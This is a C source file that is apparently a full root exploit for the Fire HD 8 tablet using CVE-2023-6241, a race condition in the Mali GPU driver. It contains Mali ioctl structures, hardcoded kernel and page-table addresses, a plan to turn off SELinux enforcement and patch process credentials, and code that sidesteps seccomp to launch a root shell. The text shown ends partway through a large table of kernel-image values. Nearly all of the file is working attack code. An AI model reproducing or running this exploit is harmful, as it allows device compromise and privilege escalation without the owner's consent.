/*
 * root.c — onyx Fire HD 8 (PS7331.4463N) end-to-end root via CVE-2023-6241.
 * ==========================================================================
 * Chain (all from unprivileged adb shell):
 *   1. pre-fork pte_child (fresh mm, no mali state)
 *   2. per attempt: fresh kbase ctx, jit region (C2=2048 commit), setup
 *      fault to F1=30000 pages, faulted CPU mapping over the trim range
 *      (widens the free's lock-free window), pool pre-fill (36000 pages
 *      alloc+free => kctx+device pools full => the trim spill reaches the
 *      buddy allocator), then the 6241 race: fault@F2 + delayed JIT_FREE
 *   3. hit check: 5 freed-range probe writes DONE (stale MMU entries live)
 *   4. pte_child faults a fresh 1.5GB mapping: its PTE pages come from the
 *      buddy LIFO head — the trim-freed stale pages (kbase GFP_HIGHUSER is
 *      UNMOVABLE, same migratetype as CPU PTE allocations)
 *   5. identify which stale page backs which child chunk: 11-step
 *      SIGSEGV binary search (entry k of stale page p <- valid PTE if
 *      bit k-1 of p set, else 0)
 *   6. linear 2MB phys windows via entry[1..511] of the live stale page;
 *      sweep for the "Linux vers" banner -> kernel phys base
 *   7. patch selinux_state.enforcing = 0 (addr from enforcing_setup disasm)
 *   8. sweep DRAM for the cred pattern (8x u32 2000) -> patch uid/caps
 *   9. getuid()==0 -> exec /system/bin/sh
 */

#define _GNU_SOURCE
#include <sched.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <signal.h>
#include <unistd.h>
#include <ucontext.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/* older/newer musl headers rename these; the arm32 ABI numbers are fixed */
#ifndef __NR_gettimeofday
#define __NR_gettimeofday 78
#endif

/* ---- app-context (zygote seccomp) survival kit ----
 * Fire OS app seccomp blocks clock_gettime/bpf/userfaultfd/keyctl with
 * SIGSYS. A handler names the offender at death instead of a silent
 * kill, and wall_sec() avoids clock_gettime entirely. */
static void sigsys_hdl(int sig, siginfo_t *si, void *uc)
{
    (void)sig; (void)uc;
    char b[80];
    int n = snprintf(b, sizeof b, "[!] SIGSYS: syscall %d blocked by seccomp\n",
                     (int)(long)si->si_syscall);
    if (n > 0) { ssize_t w = write(2, b, (size_t)n); (void)w; }
    _exit(120);
}

static void install_sigsys(void)
{
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_sigaction = sigsys_hdl;
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGSYS, &sa, NULL);
}

/* wallclock seconds via gettimeofday syscall (clock_gettime is blocked) */
static long long wall_sec(void)
{
    struct { long s, us; } tv;
    if (syscall(__NR_gettimeofday, &tv, 0) == 0) return (long long)tv.s;
    struct stat st;
    if (stat("/", &st) == 0) return (long long)st.st_mtime;
    return 0;
}
#include <time.h>
#include <unistd.h>

#include <stdarg.h>

/* ---------------- colorized auto logging (kernelsnitch palette) ---------
 * Full unbuffered log (plain text, [HH:MM:SS] prefix, NO ANSI codes) is always
 * written to $HOME/logs/mali-root-termux-<ts>.log (MALI_LOG_DIR / MALI_LOG_FILE
 * override).  Screen prints the SAME full log with kernelsnitch-style colored
 * tags ([+] green, [-]/[!] red, [*] yellow, [***] green, timestamp gray).
 * Colors auto-disable when stdout is redirected to a file/pipe. */
#define LOG_COLOR_GREEN  "\033[32m"
#define LOG_COLOR_RED    "\033[31m"
#define LOG_COLOR_YELLOW "\033[33m"
#define LOG_COLOR_GRAY   "\033[90m"
#define LOG_COLOR_RESET  "\033[0m"

static int g_log_fd = -1;
static char g_log_path[512];
static int g_color_stdout = 0;

static void fmt_clock(char out[16]) {
    long long s = wall_sec();
    time_t t = (time_t)s;
    struct tm tmv;
    memset(&tmv, 0, sizeof tmv);
    localtime_r(&t, &tmv);
    snprintf(out, 16, "%02d:%02d:%02d", tmv.tm_hour % 24, tmv.tm_min, tmv.tm_sec);
}

static const char *tag_color(const char *m) {
    if (strncmp(m, "[***]", 5) == 0) return LOG_COLOR_GREEN;
    if (strncmp(m, "[+]", 3) == 0)    return LOG_COLOR_GREEN;
    if (strncmp(m, "[ok]", 4) == 0)   return LOG_COLOR_GREEN;
    if (strncmp(m, "[-]", 3) == 0)    return LOG_COLOR_RED;
    if (strncmp(m, "[!]", 3) == 0)    return LOG_COLOR_RED;
    if (strncmp(m, "[*]", 3) == 0)    return LOG_COLOR_YELLOW;
    if (strncmp(m, "[run]", 5) == 0)  return LOG_COLOR_YELLOW;
    return NULL;
}

static void write_full(int fd, const char *b, size_t n) {
    size_t off = 0;
    while (off < n) {
        ssize_t w = write(fd, b + off, n - off);
        if (w < 0) { if (errno == EINTR) continue; break; }
        if (w == 0) break;
        off += (size_t)w;
    }
}

static int mlog_emit(const char *fmt, va_list ap) {
    char msg[4096];
    int n = vsnprintf(msg, sizeof msg, fmt, ap);
    if (n < 0) return 0;
    char clk[16];
    fmt_clock(clk);

    /* 1. Plain line to log file (never contains ANSI escape codes). */
    char plain[4200];
    int pl = snprintf(plain, sizeof plain, "[%s] %s", clk, msg);
    if (pl > 0) {
        size_t plen = (size_t)pl < sizeof plain ? (size_t)pl : sizeof plain - 1;
        if (g_log_fd >= 0) write_full(g_log_fd, plain, plen);
    }

    /* 2. Colored line to screen (same full content, tag colored like kernelsnitch). */
    const char *tc = tag_color(msg);
    char col[4400];
    int cl;
    if (g_color_stdout && tc) {
        /* color the [HH:MM:SS] timestamp gray and the leading tag, body default */
        const char *sp = strchr(msg, ' ');
        if (sp) {
            int taglen = (int)(sp - msg);
            cl = snprintf(col, sizeof col, LOG_COLOR_GRAY "[%s] " LOG_COLOR_RESET
                          "%s%.*s" LOG_COLOR_RESET "%s",
                          clk, tc, (taglen < 200 ? taglen : 200), msg, sp);
        } else {
            cl = snprintf(col, sizeof col, LOG_COLOR_GRAY "[%s] " LOG_COLOR_RESET
                          "%s%s", clk, tc, msg);
        }
    } else if (g_color_stdout) {
        cl = snprintf(col, sizeof col, LOG_COLOR_GRAY "[%s] " LOG_COLOR_RESET "%s", clk, msg);
    } else {
        cl = pl;
        if (cl > 0) memcpy(col, plain, (size_t)cl < sizeof col ? (size_t)cl : sizeof col);
    }
    if (cl > 0) {
        size_t clen = (size_t)cl < sizeof col ? (size_t)cl : sizeof col - 1;
        write_full(STDOUT_FILENO, col, clen);
    }
    return n;
}

static int mlog_printf_impl(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    int r = mlog_emit(fmt, ap);
    va_end(ap);
    return r;
}

static int mlog_fprintf_impl(FILE *fp, const char *fmt, ...) {
    va_list ap;
    /* Never hijack IPC writes to the child pipe (cin): pass them straight through. */
    if (fp != stdout && fp != stderr) {
        va_start(ap, fmt);
        int r = vfprintf(fp, fmt, ap);
        va_end(ap);
        return r;
    }
    va_start(ap, fmt);
    int r = mlog_emit(fmt, ap);
    va_end(ap);
    return r;
}

static void init_auto_log(void) {
    const char *env_file = getenv("MALI_LOG_FILE");
    const char *env_dir = getenv("MALI_LOG_DIR");
    const char *home = getenv("HOME");
    g_color_stdout = isatty(STDOUT_FILENO) ? 1 : 0;
    /* Allow forcing color even into a pipe (CLICOLOR_FORCE=1) */
    const char *cf = getenv("CLICOLOR_FORCE");
    if (cf && atoi(cf)) g_color_stdout = 1;

    time_t t = (time_t)wall_sec();
    struct tm tmv;
    localtime_r(&t, &tmv);
    char stamp[32];
    snprintf(stamp, sizeof stamp, "%04d%02d%02d-%02d%02d%02d",
             tmv.tm_year + 1900, tmv.tm_mon + 1, tmv.tm_mday,
             tmv.tm_hour, tmv.tm_min, tmv.tm_sec);

    if (env_file && env_file[0]) {
        snprintf(g_log_path, sizeof g_log_path, "%s", env_file);
        g_log_fd = open(g_log_path, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
    }
    static char home_logs[384];
    char cand_dirs[4][384];
    int nd = 0;
    cand_dirs[0][0] = 0;
    if (env_dir && env_dir[0]) snprintf(cand_dirs[nd++], 384, "%s", env_dir);
    if (home && home[0]) {
        snprintf(home_logs, sizeof home_logs, "%s/logs", home);
        snprintf(cand_dirs[nd++], 384, "%s", home_logs);
    }
    snprintf(cand_dirs[nd++], 384, "/data/local/tmp");
    for (int i = 0; i < nd && g_log_fd < 0; i++) {
        if (mkdir(cand_dirs[i], 0755) != 0 && errno != EEXIST) continue;
        snprintf(g_log_path, sizeof g_log_path, "%s/mali-root-termux-%s.log", cand_dirs[i], stamp);
        g_log_fd = open(g_log_path, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
        if (g_log_fd >= 0) {
            char latest[512], rel[64];
            snprintf(latest, sizeof latest, "%s/mali-root-termux-latest.log", cand_dirs[i]);
            snprintf(rel, sizeof rel, "mali-root-termux-%s.log", stamp);
            unlink(latest);
            (void)symlink(rel, latest);
        }
    }
    if (g_log_fd < 0) g_log_path[0] = 0;
}

#define printf mlog_printf_impl
#define fprintf mlog_fprintf_impl

struct kbase_ioctl_version_check { uint16_t major, minor; };
#define IOC_VERSION_CHECK _IOWR(0x80, 0, struct kbase_ioctl_version_check)
struct kbase_ioctl_set_flags { uint32_t create_flags; };
#define IOC_SET_FLAGS     _IOW(0x80, 1, struct kbase_ioctl_set_flags)
struct kbase_ioctl_job_submit { uint64_t addr; uint32_t nr_atoms, stride; };
#define IOC_JOB_SUBMIT    _IOW(0x80, 2, struct kbase_ioctl_job_submit)
union kbase_ioctl_mem_alloc {
    struct { uint64_t va_pages, commit_pages, extent, flags; } in;
    struct { uint64_t flags, gpu_va; } out;
};
#define IOC_MEM_ALLOC     _IOWR(0x80, 5, union kbase_ioctl_mem_alloc)
union kbase_ioctl_mem_query {
    struct { uint64_t gpu_addr, query; } in;
    struct { uint64_t value; } out;
};
#define IOC_MEM_QUERY     _IOWR(0x80, 6, union kbase_ioctl_mem_query)
#define IOC_MEM_FREE      _IOW(0x80, 7, uint64_t)
struct kbase_ioctl_mem_jit_init {
    uint64_t va_pages;
    uint8_t max_allocations, trim_level, group_id, padding[5];
};
#define IOC_JIT_INIT_V2   _IOW(0x80, 14, struct kbase_ioctl_mem_jit_init)
struct kbase_ioctl_mem_sync {
    uint64_t handle, user_addr, size;
    uint8_t type; uint8_t padding[7];
};
#define IOC_MEM_SYNC      _IOW(0x80, 15, struct kbase_ioctl_mem_sync)

#define BASE_MEM_MAP_TRACKING_HANDLE (3ull << 12)
#define P_CPU_RD (1u << 0)
#define P_CPU_WR (1u << 1)
#define P_GPU_RD (1u << 2)
#define P_GPU_WR (1u << 3)
#define P_SAME_VA (1u << 13)

#define REQ_CS          (1u << 1)
#define REQ_SOFT_JOB    (1u << 9)
#define REQ_SPECIFIC_GROUP (1u << 11)
#define REQ_JIT_ALLOC   (REQ_SOFT_JOB | 0x9)
#define REQ_JIT_FREE    (REQ_SOFT_JOB | 0xa)

struct base_jd_atom_v2 {
    uint64_t jc, udata[2], extres_list;
    uint16_t nr_extres, compat_core_req;
    struct { uint8_t atom_id, dependency_type; } pre_dep[2];
    uint8_t atom_number, prio, device_nr, padding[1];
    uint32_t core_req;
    uint8_t thro;
    uint8_t pad2[7];
};
_Static_assert(sizeof(struct base_jd_atom_v2) == 56, "atom_v2 layout");

struct base_jit_alloc_info {
    uint64_t gpu_alloc_addr, va_pages, commit_pages, extent;
    uint8_t id, bin_id, max_allocations, flags, padding[2];
    uint16_t usage_id;
};

struct jd_event { uint32_t event_code; uint8_t atom_number; uint8_t pad[3]; uint64_t udata[2]; };

struct wv_job {
    uint32_t exception_status, first_incomplete;
    uint64_t fault_pointer;
    uint32_t w0;
    uint16_t dep1, dep2;
    uint64_t next;
    uint64_t address;
    uint32_t wtype, pad;
    uint64_t value;
} __attribute__((packed));

/* ---- geometry / constants ---- */
#define C2       2048ull
#define F1       150000ull   /* trim spill (~58K) > both pools (2x16384):
                             * the stale tail [F1+1..F2] lands on the buddy
                             * LIFO head where the child's PTE pages come
                             * from */
#define RACE_GROW 4096ull
#define F2       (F1 + RACE_GROW)
#define STALE_LO (F1 + 1)          /* 60001 .. 62048 inclusive */
#define STALE_N  4096
/* The child's stale PTE pages are the first UNMOVABLE allocations after the
 * trim free, i.e. the TOP stale pages.  Restrict all GPU writes to the top
 * IDENT_N / SCAN_N pages so freed pages already reused by the kernel are
 * not corrupted (the scan rebooted when writing all 4096 pages per step). */
#define IDENT_N  512
#define IDENT_LO (STALE_N - IDENT_N)
#define SCAN_N   256
#define SCAN_LO  (STALE_N - SCAN_N)
/* empirically the child's live PTE pages are the TOP ~100 stale pages
 * (first chunks fault first, buddy is LIFO) — only write that range to
 * keep the wild-page blast radius small */
#define WLO      0              /* ident writes: mid-range tables only.
                                      * 2026-10-26: the TOP L2 table of the
                                      * stale range (pages ~1949+) is the first
                                      * reclaimed (LIFO) and its GPU entries
                                      * are garbage on some boots - writing
                                      * there wedges the kbase fault worker.
                                      * The mid-range tables (~1024..1536)
                                      * stay consistent; the child scans all
                                      * stale pages regardless. */
#define VA_PAGES 200000ull
#define PREFILL  36000ull
#define DRAIN    20000ull

#define TEXT_VA   0xffffff8008080000ull
#define MODPROBE_PATH_VA 0xffffff800b5818acull
#define BANNER_VOFF 0xCC0DB0ull           /* "Linux version" vaddr - TEXT_VA */
#define SEL_ENF_VA 0xffffff800941aed4ull  /* selinux_state.enforcing */
#define PTE_LO    0x753ull                /* V|page|attr4|AP|SH|AF, nG=0 */
#define PTE(x)    ((x) | PTE_LO | (1ull << 54)) /* + UXN */
#define DRAM_BASE 0x0ull
#define DRAM_TOP  0x100000000ull          /* 3GB device */
#define IDPHYS    0x40A00000ull           /* safe phys for ident probes */
#define MAXLIVE   64

/* first 16 bytes of the arm64 Image at _text ("MZ" hdr) for verification */
static uint64_t img_phys_base = 0x40080000ull;
static uint64_t diag_phys = 0;
static uint64_t modprobe_phys = 0;
static uint64_t modprobe_off = 0;
static uint64_t g_pm_phys = 0, g_lin_base = 0;

static const unsigned char IMG_HEAD[16] = {
    0x00, 0x80, 0xbd, 0x14, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00
};
/* first 8 bytes of each kernel image page: phys 0x40080000+p*0x1000 */
static const unsigned long long IDTAB[4096] = {
    0x0000000014bd8000ULL, 0xf9001bf3d10143ffULL, 0xa9055ff8a90467faULL, 0x9104c3fda9137fffULL, 0xa90007e02a0003e0ULL, 0xa9126ffcd10603ffULL, 0xf2a36248d296d6c8ULL, 0xf2af5fa8d28697c8ULL,
    0xf2ac9248d2830ae8ULL, 0xf2ae2a68d2953ca8ULL, 0x5455e7c0eb08001fULL, 0xf2f033c8f2d83368ULL, 0xf2a66e68d29fc1c8ULL, 0x5406188deb08001fULL, 0xf2fd7988f2d8f708ULL, 0xf2bb1c28d2887e08ULL,
    0x5435ebedeb08001fULL, 0xf2f9caa8f2da5328ULL, 0xf2be67c8d28c2368ULL, 0xf2fac3e8f2dfd468ULL, 0xf2bdfaa8d289e868ULL, 0xf2bdf428d2939688ULL, 0xf2da8de8f2ad1b08ULL, 0xf2f999a8f2d17968ULL,
    0xeb08001ff2f23568ULL, 0x544f4e20eb08001fULL, 0xd29d1de8541e9a2dULL, 0xf2ab7228d293fdc8ULL, 0x544ff401eb08001fULL, 0xf2cd8088f2aa90e8ULL, 0xf2e0df48f2ca36a8ULL, 0xeb08001ff2f2a568ULL,
    0xf2c4a128f2a94cc8ULL, 0xf2caf308f2b97028ULL, 0xb0011dc8544cf421ULL, 0xf2ee3c28f2c9d588ULL, 0xf2bb9ca8d2851148ULL, 0x544a2c20eb08001fULL, 0xf2e74d48f2dbf588ULL, 0xeb08001ff2f3f848ULL,
    0xf2ca0388f2a79428ULL, 0xd288ea2854487b80ULL, 0xd28ed84854480f60ULL, 0x90011dc854487421ULL, 0xf2a4d468d281fca8ULL, 0x542c860deb08001fULL, 0xf2eeaec8f2ce7408ULL, 0x913ed108f0011d08ULL,
    0xf2d319c8f2af3808ULL, 0xd29a0688542b4b0dULL, 0xeb08001ff2f32988ULL, 0x14027aff91331108ULL, 0xf2e12aa8f2cc0f08ULL, 0xd298608854437360ULL, 0xf2a2e3a8d28fb3e8ULL, 0xf2d9b8a8f2b17f48ULL,
    0xf2e66388f2c65f88ULL, 0xeb08001ff2f6e3c8ULL, 0xf2cced28f2b3e1e8ULL, 0xf2cd9e08f2a80de8ULL, 0xd2899ca854172d0cULL, 0xeb08001ff2f01f88ULL, 0x9110410890011e08ULL, 0x543e7401eb08001fULL,
    0xf2e1ae48f2d27668ULL, 0xf2ed1568f2da84e8ULL, 0xf2ab36e8d2840ae8ULL, 0xf2b1e4a8d28c9768ULL, 0xf2a77f08d28c9768ULL, 0x1402246f91338108ULL, 0xf2d885a8f2b08308ULL, 0xd2886de8543ba540ULL,
    0xd294e0085425adccULL, 0xeb08001ff2fbffa8ULL, 0xf2c68f28f2b47e08ULL, 0xf2de4be8f2ab55e8ULL, 0xd28bb028541566ccULL, 0xeb08001ff2ff3e68ULL, 0xf2cce308f2bccdc8ULL, 0xf2a29188d28f0308ULL,
    0xf2adea08d284e388ULL, 0xf2c8b408f2ac3b68ULL, 0xb0011d485434f421ULL, 0xf2bbac48d28fff08ULL, 0xd289c2081401f711ULL, 0xeb08001ff2fa0de8ULL, 0x54351900eb08001fULL, 0xf2dcf248f2a952c8ULL,
    0xb0011d285431f421ULL, 0xf2e5ffc8f2daa528ULL, 0xeb08001ff2ff6888ULL, 0xeb08001ff2fe9988ULL, 0xf2ef3788f2dd4a48ULL, 0x910c0108f0011bc8ULL, 0xf2d00528f2a1ea28ULL, 0x5421d06ceb08001fULL,
    0x542df401eb08001fULL, 0xd28e542854306640ULL, 0xf2e84668f2d5d3a8ULL, 0x91222108d0011ba8ULL, 0xf2c72328f2b414e8ULL, 0xf2e547a8f2d146a8ULL, 0xeb08001ff2fbf228ULL, 0xd28258281401ab11ULL,
    0xf2cd26c8f2a13228ULL, 0xf2f31448f2cafba8ULL, 0x912c3108d0011c28ULL, 0xeb08001ff2e3a7c8ULL, 0xf2b29388d298aba8ULL, 0x54277401eb08001fULL, 0xd29db288542ad7a0ULL, 0xf2f776c8f2c14a88ULL,
    0xf2f6ba68f2d1f748ULL, 0xeb08001ff2e70d08ULL, 0x541f1b2ceb08001fULL, 0xd29f93a814017b11ULL, 0xf2d46608f2a395e8ULL, 0xf2f0c2a8f2ce6028ULL, 0x9115610890011b88ULL, 0xf2d80248f2b12a68ULL,
    0xf2f9b9c8f2d49368ULL, 0xeb08001ff2e87ac8ULL, 0x5420f401eb08001fULL, 0x54207401eb08001fULL, 0x541ff401eb08001fULL, 0xd293a8c814015311ULL, 0xeb08001ff2e18dc8ULL, 0xf2d14d28f2b90348ULL,
    0xf2c3a728f2ad6008ULL, 0xf2c8e348f2ba2708ULL, 0xb0011ac8541cf421ULL, 0xf2b676e8d29cbda8ULL, 0xf2aabd08d2981348ULL, 0x54215e20eb08001fULL, 0xf0011a88541af421ULL, 0xf2b19388d28c6728ULL,
    0x54202ba0eb08001fULL, 0xf2a19d88d294c908ULL, 0x541f61a0eb08001fULL, 0xf2fca4a8f2d8ad48ULL, 0xf2fa46a8f2c18088ULL, 0x541e2fa0eb08001fULL, 0xf2f97568f2ca4508ULL, 0xf2fda2a8f2c19d08ULL,
    0x911ce108b0011aa8ULL, 0xf2c4ff48f2b3b5e8ULL, 0xd286b2a8541c3320ULL, 0xeb08001ff2ec0d28ULL, 0xcb0800289106c108ULL, 0x1400b2fc911e4108ULL, 0xf2f55268f2d830c8ULL, 0xf2d0f568f2a13088ULL,
    0xd0011a285411f421ULL, 0xf2b51d68d282d528ULL, 0xf2ad0ea8d2963228ULL, 0xd00119e854107421ULL, 0xb0011a88540ff421ULL, 0xf2ac4c28d28604e8ULL, 0x541772c0eb08001fULL, 0xf2e37768f2c371e8ULL,
    0x91168108d0011ae8ULL, 0x9127d108d0011a68ULL, 0xf2c4a768f2b979e8ULL, 0xd28a1fe854157440ULL, 0xd286c5e854150fc0ULL, 0xeb08001ff2f940e8ULL, 0x1400939d913d5108ULL, 0x1400ab10910c6108ULL,
    0x1400a710910ff108ULL, 0xeb08001ff2e8dec8ULL, 0xeb08001ff2ec8448ULL, 0xd28747a814009b11ULL, 0xd28bfc281400965aULL, 0xeb08001ff2e9c908ULL, 0xf2df63a8f2a536c8ULL, 0xeb08001ff2ebd528ULL,
    0xf2c3b2e8f2bba268ULL, 0xf2da9f48f2b20d68ULL, 0xb0011a685404f421ULL, 0xf2bc3488d290dac8ULL, 0xf2bbc2e8d29400c8ULL, 0x540e5360eb08001fULL, 0x14006f1091334108ULL, 0x90011a0814006b11ULL,
    0x14006710913b5108ULL, 0x1400631091363108ULL, 0x9110510890011988ULL, 0x14005b159102a108ULL, 0x9138710890011a08ULL, 0xb00119881400531bULL, 0x9108c108f0011908ULL, 0x900118e814004b1bULL,
    0x1400471091017108ULL, 0xd001188814004311ULL, 0x14003f1091180108ULL, 0x91106108d00118a8ULL, 0x140037109100a108ULL, 0x140033159112a108ULL, 0xf001184814002ed6ULL, 0x912e1108f0011848ULL,
    0x900118a8140026d6ULL, 0x91186108f0011a28ULL, 0x9121a10890011888ULL, 0xf00118c814001b11ULL, 0x140017109126d108ULL, 0x91220108d0011968ULL, 0x9107d108900118e8ULL, 0x14000ad5910d4108ULL,
    0xb001196814000711ULL, 0x1400031091078108ULL, 0x3940010af9000be8ULL, 0x880c7d4b1140412bULL, 0xf9427908b001d3a8ULL, 0xd65f03c0f84307f5ULL, 0x8b0b012b927ced6bULL, 0xf940b808b90013e8ULL,
    0x6b0802bf51002108ULL, 0x2a0803e054000061ULL, 0xb9450ac9540000ebULL, 0x928002a0d65f03c0ULL, 0xd50342dfd53b4228ULL, 0x97fffabf2a1f03e2ULL, 0x128002a014000008ULL, 0x2a09151312166908ULL,
    0x17fffff3b4ffff89ULL, 0x910043fda9017bfdULL, 0x528000b614000004ULL, 0x17ffffeb54000081ULL, 0xf944114d540002c0ULL, 0x7100051fb9457908ULL, 0x7100013fb9450929ULL, 0x2a1f03e9d51b4229ULL,
    0xd53b42293727ff89ULL, 0xb90000b32a0703f3ULL, 0xcb09002a92400289ULL, 0x940501c6f8008e88ULL, 0x489ffd2a1100054aULL, 0x12001d0cd65f03c0ULL, 0xd65f03c0d5033fdfULL, 0xa9bf7bfdd65f03c0ULL,
    0x910043fda9017bfdULL, 0xaa1403e22a1f03e1ULL, 0x9115d80090014d00ULL, 0xf2ffffe9d2dff7e9ULL, 0xf9454529f94007e8ULL, 0xb4000120940a5da3ULL, 0x2a1f03e8f94032b7ULL, 0x110005085ac00908ULL,
    0x5ac009084b090157ULL, 0x97fffa91f9000fe8ULL, 0x540006887100411fULL, 0x910003e0b94033e8ULL, 0x910063e035000248ULL, 0xf901bc1ff901c01fULL, 0xf94002bb912d22b5ULL, 0xc80bfd0acb09014aULL,
    0x321d03e0350000a0ULL, 0x54000700ea08035fULL, 0xd360fc00ca000220ULL, 0xf9400517910f02b5ULL, 0xf940033935ffea95ULL, 0x94014e86381f82a8ULL, 0xa9414ff4a9427bfdULL, 0x7100011f1100fd09ULL,
    0x320007e1911d0000ULL, 0xf9800131b9001a68ULL, 0xd65f03c09102c3ffULL, 0xf9410b4cf9410b6bULL, 0xaa0003f79400bdc7ULL, 0x8b080134d538d089ULL, 0xf0019f62f2d81ba0ULL, 0xf81d83a99a86014aULL,
    0x948c031d17ffff7cULL, 0x90019f69d503201fULL, 0xd518200ad5033fdfULL, 0xa94467faa9455ff8ULL, 0xd5382029d50342dfULL, 0xfa08015fda9f314aULL, 0xeb1b035ff940035aULL, 0xf9041a68f9441669ULL,
    0x885f7d09f9800111ULL, 0xd538202bf9400b0aULL, 0x9101600954000341ULL, 0x1100054a91202289ULL, 0xb904c68812001d08ULL, 0xf9042e7f948bf8edULL, 0xa9437bfd2a0003f7ULL, 0x340010c8b9403e68ULL,
    0xd001d98835ffe2b6ULL, 0x948bbf1d17ffffc8ULL, 0xd5033fdfd518202bULL, 0xf980011191202108ULL, 0x54000cc0eb08015fULL, 0xeb08013ff9454529ULL, 0xb100114aaa0903eaULL, 0x910183fda9067bfdULL,
    0x540007c0eb13011fULL, 0xd50342dfd53b422cULL, 0xf2bc6a69d29ef9e9ULL, 0xb4000188f941ad08ULL, 0xf9401d088b091508ULL, 0xb50005f4b5000616ULL, 0x2a1f03e8d51b422cULL, 0xd518200d9140098dULL,
    0x90019e80350002c9ULL, 0xb940194bd538410aULL, 0x485fff3cd503205fULL, 0xaa0203f4aa0303f6ULL, 0xf81d0ff5d65f03c0ULL, 0xb9401a68d65f03c0ULL, 0xd0019e48b4000380ULL, 0xb4000040f9400660ULL,
    0xeb1a011ff9400348ULL, 0x489ffe6811000508ULL, 0xf94007e8f0019d29ULL, 0x9114c129aa1f03e8ULL, 0x9280017714000008ULL, 0x54fffe62eb08027fULL, 0xb9401aa8373ff688ULL, 0xaa0803e1a900a7e2ULL,
    0xf9429517f001ccc8ULL, 0xb9002bffb90033ffULL, 0x340000c94ac84109ULL, 0xb0019f80320403e9ULL, 0x35ffffaac80afe69ULL, 0x9b09354a14000004ULL, 0xf943f2b4d5384115ULL, 0x5200028837000555ULL,
    0xd50339bfd63f0100ULL, 0x9100418e93407d8cULL, 0xb9001b4851000508ULL, 0x320003e0b9401ae8ULL, 0xf1000d3f93c90929ULL, 0xf908341ff908300aULL, 0xf81d0ff517ffffdeULL, 0xf940010836200069ULL,
    0x9120212990017e29ULL, 0x350002083941e108ULL, 0xf2e40720f2c78880ULL, 0xeb1802fff94002f8ULL, 0xd538d08814000007ULL, 0x321c03eb32000beaULL, 0x5100111b121d1108ULL, 0xf9000aff9401c264ULL,
    0x370000c83940da68ULL, 0xd001d7d3d001d7dcULL, 0xf0017dc9b989d268ULL, 0x540002817100051fULL, 0xb9410e88d503203fULL, 0x370ffee8f9400328ULL, 0x910143ffaa0803e0ULL, 0xd34afd299b097d49ULL,
    0x320003e8b40002a1ULL, 0xf8696908f9408ac8ULL, 0xb9401aa8373ffc48ULL, 0x11000508320003e0ULL, 0xd28461401400000bULL, 0xda9f314a9a8983e9ULL, 0xf942c500d5384108ULL, 0x910ba129b0011629ULL,
    0x885f7e88f9800291ULL, 0x9280012bf944c14aULL, 0xf900210af9000109ULL, 0x321f03ed320003ebULL, 0xb989d18bd0019bafULL, 0x54000c428b518251ULL, 0xf9400298f940169cULL, 0xf9005388f9403f88ULL,
    0xf9004b889b1a7d08ULL, 0xd34ffdf217ffff8fULL, 0xaa0903f2f9003772ULL, 0x90019ca9f940dee8ULL, 0xf9403d4bb5ffff4bULL, 0x9280000af9001beaULL, 0xa902abebf90003e8ULL, 0xeb09019ff940054cULL,
    0xb9401b28d5384119ULL, 0xf100015fcb08012aULL, 0xf94036a9f9003ea9ULL, 0x1400000254ffff4bULL, 0xd0017c89f9400ac8ULL, 0x9b0e7dee9acb09ceULL, 0x8b11020f9b0f4812ULL, 0xf00116c3b9401ac8ULL,
    0x39403108f001cac9ULL, 0xeb13037ff94087f3ULL, 0x91276108f94013e8ULL, 0xd0019ae9d65f03c0ULL, 0x9ad52129320003e9ULL, 0xaa0003f5f9000bf5ULL, 0x54000100ea0a0129ULL, 0xda89552beb0a0129ULL,
    0xb9401a88320003e0ULL, 0x8b0912a9372004e1ULL, 0xaa0003f51400002eULL, 0x34000328b9499a68ULL, 0x540000c171000508ULL, 0x9a99318cf100219fULL, 0xa9436ffca94467faULL, 0xf9800111f94007e8ULL,
    0xd1116108540011a1ULL, 0x9ac70a679b117cd3ULL, 0x35fffc89b9401909ULL, 0xb94b0a6854000120ULL, 0x8b090149dac0114aULL, 0x340000c94ac84109ULL, 0x340000ca4ac9412aULL, 0xa9445ff8a94557f6ULL,
    0x8b0d1129b98009adULL, 0x9a8a3115321d03eaULL, 0x6b08017f1100056bULL, 0x8b1b098db90023edULL, 0xdac0114adac0014aULL, 0xf94002a854000061ULL, 0xeb492c1f9b0b7d29ULL, 0xf901927ff901967fULL,
    0xd538411b540009c0ULL, 0x9129bc2191002800ULL, 0xf00199e8910243fdULL, 0xeb19034894009264ULL, 0xf9400d4ba940b148ULL, 0x911f42f7b0017b57ULL, 0x911f410872a05f5cULL, 0xa9ba6ffcd65f03c0ULL,
    0xf8438f48aa1b03faULL, 0xb500006aca14016aULL, 0xcb180109f9400008ULL, 0x8b09058cf9454d8cULL, 0x1a93b12852807d0dULL, 0xdac001efb400008fULL, 0xf001cce817ffff99ULL, 0xf94002d697ffed1bULL,
    0xd53b422835fffba8ULL, 0x9105018caa1f03ebULL, 0xf9401660b4000153ULL, 0x8b170e7a910032b5ULL, 0xf85f038014000006ULL, 0x11000508b9401b48ULL, 0x11000508b9401b88ULL, 0x913bc1ad9001152dULL,
    0xeb08015ff940052aULL, 0x910083ffa9417bfdULL, 0x9a8b03eaf100015fULL, 0x1100058c885f7d6cULL, 0xb900190a5100054aULL, 0xd10143ff94894f1eULL, 0x11000508aa0503f9ULL, 0x320003e0b9401ac8ULL,
    0xb9001b0811000508ULL, 0x370801e8f94002e8ULL, 0x90019a4954000088ULL, 0x3927a11f91361800ULL, 0xd0017a49540008cbULL, 0xb9001b8811000508ULL, 0xf85f8eb7aa0803f5ULL, 0xf945b12b321a03eaULL,
    0xa90467faf9001bfbULL, 0x140000029001cc50ULL, 0x91002231b001cc32ULL, 0xd50320bf340000cdULL, 0x97fd1739aa1403e5ULL, 0xcb19011891000419ULL, 0x71000508b9401a68ULL, 0x321303faaa1603e0ULL,
